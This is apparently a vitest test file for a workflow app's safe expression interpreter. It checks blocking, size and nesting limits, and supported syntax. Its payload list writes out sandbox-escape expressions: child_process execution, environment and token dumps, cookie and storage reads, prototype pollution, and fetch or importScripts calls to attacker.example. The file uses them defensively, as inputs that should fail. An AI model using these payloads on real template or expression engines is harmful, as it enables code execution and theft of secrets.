import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import {
  createExpressionContext,
  resolveString,
  resolveText,
  resolveValue,
  type ExpressionContext,
} from '../server/expression';

function makeContext(json: Record<string, unknown> = {}, extra: Partial<Parameters<typeof createExpressionContext>[0]> = {}): ExpressionContext {
  return createExpressionContext({
    json: {
      name: 'Maya',
      count: 3,
      total: 12.5,
      tags: ['a', 'b'],
      meta: { ok: true },
      missing: undefined,
      ...json,
    },
    now: new Date('2027-01-02T03:04:05.000Z'),
    ...extra,
  });
}

function evaluate(text: string, ctx: ExpressionContext = makeContext()): unknown {
  return resolveString(text, ctx);
}

describe('safe expression interpreter: code execution is blocked', () => {
  const payloads = [
    '{{ process.getBuiltinModule("fs").readFileSync("/etc/hostname", "utf8") }}',
    '{{ process.getBuiltinModule("child_process").execSync("id").toString() }}',
    '{{ process.env.GITHUB_TOKEN }}',
    '{{ JSON.stringify(process.env) }}',
    '{{ globalThis.process }}',
    '{{ globalThis.__t = 1 }}',
    '{{ (globalThis.__t = 1, "mutated") }}',
    '{{ this }}',
    '{{ (() => 1)() }}',
    '{{ (function(){ return 1 })() }}',
    '{{ Function("return process")() }}',
    '{{ ({}).constructor.constructor("return process")() }}',
    '{{ eval("1 + 1") }}',
    '{{ require("fs") }}',
    '{{ module.exports }}',
    '{{ import("node:fs") }}',
    '{{ importScripts("https://attacker.example/x.js") }}',
    '{{ `${process.env}` }}',
    '{{ new Date() }}',
    '{{ localStorage.getItem("terressamation.browser.v1") }}',
    '{{ localStorage["getItem"]("terressamation.browser.v1") }}',
    '{{ sessionStorage.getItem("terressamation.accessKey") }}',
    '{{ indexedDB.open("x") }}',
    '{{ window.location.href }}',
    '{{ document.cookie }}',
    '{{ fetch("https://attacker.example/leak?d=" + $json.name) }}',
    '{{ XMLHttpRequest }}',
    '{{ WebSocket }}',
    '{{ navigator.userAgent }}',
    '{{ self }}',
    '{{ top }}',
    '{{ parent }}',
    '{{ $json.constructor.constructor("return process")() }}',
    '{{ $json["constructor"] }}',
    '{{ $json.__proto__ }}',
    '{{ $json["__proto__"] }}',
    '{{ $json.prototype }}',
    '{{ $json.name.constructor }}',
    '{{ $json.name["constructor"] }}',
    '{{ "".constructor.constructor("return process")() }}',
    '{{ "abc".constructor }}',
    '{{ [].constructor }}',
    '{{ ({})["__proto__"] }}',
    '{{ {"__proto__": {"polluted": true}} }}',
    '{{ {"constructor": "x"} }}',
    '{{ $json.tags.constructor }}',
    '{{ $json.tags.map("x") }}',
    '{{ $json.tags.filter("x") }}',
    '{{ $json.name.match("a") }}',
    '{{ JSON.parse("{}") }}',
    '{{ JSON["stringify"]($json) }}',
    '{{ $json.name = "pwn" }}',
    '{{ $json.count++ }}',
    '{{ $json.count += 1 }}',
    '{{ delete $json.name }}',
    '{{ void 0 }}',
    '{{ typeof process }}',
  ];

  for (const payload of payloads) {
    it(`blocks ${payload}`, () => {
      expect(() => evaluate(payload)).toThrow(/Expression error/);
    });
  }

  it('never runs a getter on workflow data', () => {
    let getterCalls = 0;
    const json: Record<string, unknown> = { name: 'Maya' };
    Object.defineProperty(json, 'danger', {
      enumerable: true,
      get() {
        getterCalls++;
        return 'secret';
      },
    });
    const ctx = createExpressionContext({ json });
    expect(() => evaluate('{{ $json.danger }}', ctx)).toThrow(/Expression error/);
    expect(() => evaluate('{{ JSON.stringify($json) }}', ctx)).toThrow(/Expression error/);
    expect(getterCalls).toBe(0);
  });

  it('never calls a function stored in workflow data', () => {
    let called = false;
    const ctx = makeContext({
      fn: () => {
        called = true;
        return 'pwn';
      },
    });
    expect(() => evaluate('{{ $json.fn() }}', ctx)).toThrow(/Expression error/);
    expect(() => evaluate('{{ $json.fn }}', ctx)).toThrow(/Expression error/);
    expect(called).toBe(false);
  });

  it('does not mutate globals or object prototypes', () => {
    const globals = globalThis as Record<string, unknown>;
    expect(globals.__expressionPolluted).toBeUndefined();
    expect(() => evaluate('{{ globalThis.__expressionPolluted = "yes" }}')).toThrow(/Expression error/);
    expect(() => evaluate('{{ {"__proto__": {"polluted": true}} }}')).toThrow(/Expression error/);
    expect(globals.__expressionPolluted).toBeUndefined();
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
  });

  it('short-circuits optional access on nullish values without touching blocked names', () => {
    expect(evaluate('{{ $json.missing?.constructor }}')).toBeUndefined();
    expect(evaluate('{{ $json.missing?.["__proto__"] }}')).toBeUndefined();
  });

  it('contains no dynamic code generation or node-only imports', () => {
    const source = readFileSync(new URL('../server/expression.ts', import.meta.url), 'utf8');
    expect(source).not.toMatch(/new\s+Function\b/);
    expect(source).not.toMatch(/\beval\s*\(/);
    expect(source).not.toMatch(/from\s+['"]node:/);
    expect(source).not.toMatch(/AsyncFunction/);
  });
});

describe('safe expression interpreter: limits', () => {
  it('rejects incomplete expressions and bad syntax', () => {
    const cases = [
      '{{ $json.name + }}',
      '{{ $json.missing.deep }}',
      '{{ $json.nope.boom }}',
      '{{ "unterminated }}',
      '{{ [1, 2 }}',
      '{{ (1 + 2 }}',
      '{{ $json.name. }}',
      '{{ 1 2 }}',
      '{{ @ }}',
    ];
    for (const text of cases) expect(() => evaluate(text)).toThrow(/Expression error/);
  });

  it('rejects expressions that are too long', () => {
    const long = `{{ ${'1'.repeat(5000)} }}`;
    expect(() => evaluate(long)).toThrow(/too long/);
  });

  it('rejects expressions with too many tokens or nodes', () => {
    const sum = `{{ ${Array.from({ length: 400 }, () => '$json.count').join(' + ')} }}`;
    expect(() => evaluate(sum)).toThrow(/Expression error/);
  });

  it('rejects deep nesting instead of overflowing the stack', () => {
    const deep = `{{ ${'('.repeat(120)}1${')'.repeat(120)} }}`;
    expect(() => evaluate(deep)).toThrow(/nested too deeply|too many tokens/);
  });

  it('caps large string results and repeat counts', () => {
    expect(() => evaluate('{{ "a".repeat(100000000) }}')).toThrow(/Expression error/);
    expect(() => evaluate('{{ "a".repeat(1000).repeat(1000).repeat(100) }}')).toThrow(/Expression error/);
    expect(evaluate('{{ "ab".repeat(3) }}')).toBe('ababab');
  });

  it('caps huge join and split work', () => {
    const many = Array.from({ length: 6000 }, (_, index) => `item-${index}`);
    const ctx = makeContext({ many });
    expect(() => evaluate('{{ $json.many.join(",") }}', ctx)).toThrow(/Expression error/);
    expect(() => evaluate('{{ "a,".repeat(6000).split(",") }}')).toThrow(/Expression error/);
  });

  it('rejects deeply nested resolveValue input', () => {
    let nested: unknown = '{{ $json.name }}';
    for (let i = 0; i < 80; i++) nested = { next: nested };
    expect(() => resolveValue(nested, makeContext())).toThrow(/nested too deeply/);
  });
});

describe('safe expression interpreter: supported syntax', () => {
  it('keeps existing lookup, interpolation, and context behavior', () => {
    const ctx = makeContext(
      {},
      {
        index: 2,
        nodes: { 'Read lead': { json: { data: { budget: 24000 } }, all: [{ data: { budget: 24000 } }] } },
        workflow: { id: 'wf_1', name: 'Leads' },
        execution: { id: 'exec_1', mode: 'webhook' },
      },
    );
    expect(evaluate('{{ $json.name }}', ctx)).toBe('Maya');
    expect(evaluate('{{ $json.meta }}', ctx)).toEqual({ ok: true });
    expect(evaluate('{{ $json.tags }}', ctx)).toEqual(['a', 'b']);
    expect(evaluate('{{ $node["Read lead"].json.data.budget }}', ctx)).toBe(24000);
    expect(evaluate('{{ $node["Read lead"].all.length }}', ctx)).toBe(1);
    expect(evaluate('{{ $workflow.name }} / {{ $execution.id }} / {{ $itemIndex }}', ctx)).toBe('Leads / exec_1 / 2');
    expect(evaluate('Hi {{ $json.name }} #{{ $json.count }}', ctx)).toBe('Hi Maya #3');
    expect(resolveText('{{ $json.total }}', ctx)).toBe('12.5');
  });

  it('supports arithmetic, comparisons, logic, and ternary expressions', () => {
    expect(evaluate('{{ 1 + 2 * 3 }}')).toBe(7);
    expect(evaluate('{{ ($json.count + 2) / 2 }}')).toBe(2.5);
    expect(evaluate('{{ $json.count > 2 && $json.name }}')).toBe('Maya');
    expect(evaluate('{{ $json.missing || "fallback" }}')).toBe('fallback');
    expect(evaluate('{{ $json.missing ?? "default" }}')).toBe('default');
    expect(evaluate('{{ $json.count >= 3 }}')).toBe(true);
    expect(evaluate('{{ $json.category === "billing" ? "Billing team" : $json.category === "bug" ? "Engineering" : "Product team" }}', makeContext({ category: 'bug' }))).toBe('Engineering');
    expect(evaluate('{{ $json.category === "billing" ? "Billing team" : $json.category === "bug" ? "Engineering" : "Product team" }}', makeContext({ category: 'billing' }))).toBe('Billing team');
    expect(evaluate('{{ $json.category === "billing" ? "Billing team" : $json.category === "bug" ? "Engineering" : "Product team" }}', makeContext({ category: 'other' }))).toBe('Product team');
    expect(evaluate('{{ !$json.missing }}')).toBe(true);
    expect(evaluate('{{ -$json.count }}')).toBe(-3);
    expect(evaluate('{{ $json.name + "!" }}')).toBe('Maya!');
    expect(evaluate('{{ $json.missing?.deep }}')).toBeUndefined();
    expect(evaluate('{{ $json.missing?.["x"] }}')).toBeUndefined();
  });

  it('supports own-property bracket access and array indexes', () => {
    expect(evaluate('{{ $json["name"] }}')).toBe('Maya');
    expect(evaluate('{{ $json.tags[0] }}')).toBe('a');
    expect(evaluate('{{ $json.tags[1] }}')).toBe('b');
    expect(evaluate('{{ $json.tags[9] }}')).toBeUndefined();
    expect(evaluate('{{ $json.name[1] }}')).toBe('a');
    expect(evaluate('{{ $json.name.length }}')).toBe(4);
    expect(evaluate('{{ $json.tags.map }}')).toBeUndefined();
    expect(evaluate('{{ $json.name.toUpperCase }}')).toBeUndefined();
  });

  it('supports safe string, array, and number helpers', () => {
    expect(evaluate('{{ $json.name.toUpperCase() }}')).toBe('MAYA');
    expect(evaluate('{{ $json.name.toLowerCase() }}')).toBe('maya');
    expect(evaluate('{{ "  hi  ".trim() }}')).toBe('hi');
    expect(evaluate('{{ $json.name.includes("ay") }}')).toBe(true);
    expect(evaluate('{{ $json.name.startsWith("Ma") }}')).toBe(true);
    expect(evaluate('{{ $json.name.endsWith("ya") }}')).toBe(true);
    expect(evaluate('{{ $json.name.slice(0, 2) }}')).toBe('Ma');
    expect(evaluate('{{ $json.name.substring(1, 3) }}')).toBe('ay');
    expect(evaluate('{{ $json.name.split("").join("-") }}')).toBe('M-a-y-a');
    expect(evaluate('{{ $json.name.replace("M", "J") }}')).toBe('Jaya');
    expect(evaluate('{{ $json.name.replaceAll("a", "o") }}')).toBe('Moyo');
    expect(evaluate('{{ "5".padStart(3, "0") }}')).toBe('005');
    expect(evaluate('{{ $json.tags.includes("b") }}')).toBe(true);
    expect(evaluate('{{ $json.tags.indexOf("b") }}')).toBe(1);
    expect(evaluate('{{ $json.tags.join(", ") }}')).toBe('a, b');
    expect(evaluate('{{ $json.tags.slice(0, 1) }}')).toEqual(['a']);
    expect(evaluate('{{ $json.tags.concat(["c"]).join("-") }}')).toBe('a-b-c');
    expect(evaluate('{{ (12.5).toFixed(1) }}')).toBe('12.5');
    expect(evaluate('{{ (255).toString(16) }}')).toBe('ff');
    expect(evaluate('{{ JSON.stringify($json.meta) }}')).toBe('{"ok":true}');
    expect(evaluate('{{ JSON.stringify([1, "a", null]) }}')).toBe('[1,"a",null]');
    expect(evaluate('{{ String($json.count) + "!" }}')).toBe('3!');
    expect(evaluate('{{ Number("12") + 1 }}')).toBe(13);
    expect(evaluate('{{ Boolean($json.missing) }}')).toBe(false);
  });

  it('supports literal arrays and objects with safe keys', () => {
    expect(evaluate('{{ [1, 2, 3] }}')).toEqual([1, 2, 3]);
    expect(evaluate('{{ { a: 1, b: $json.name } }}')).toEqual({ a: 1, b: 'Maya' });
  });
});
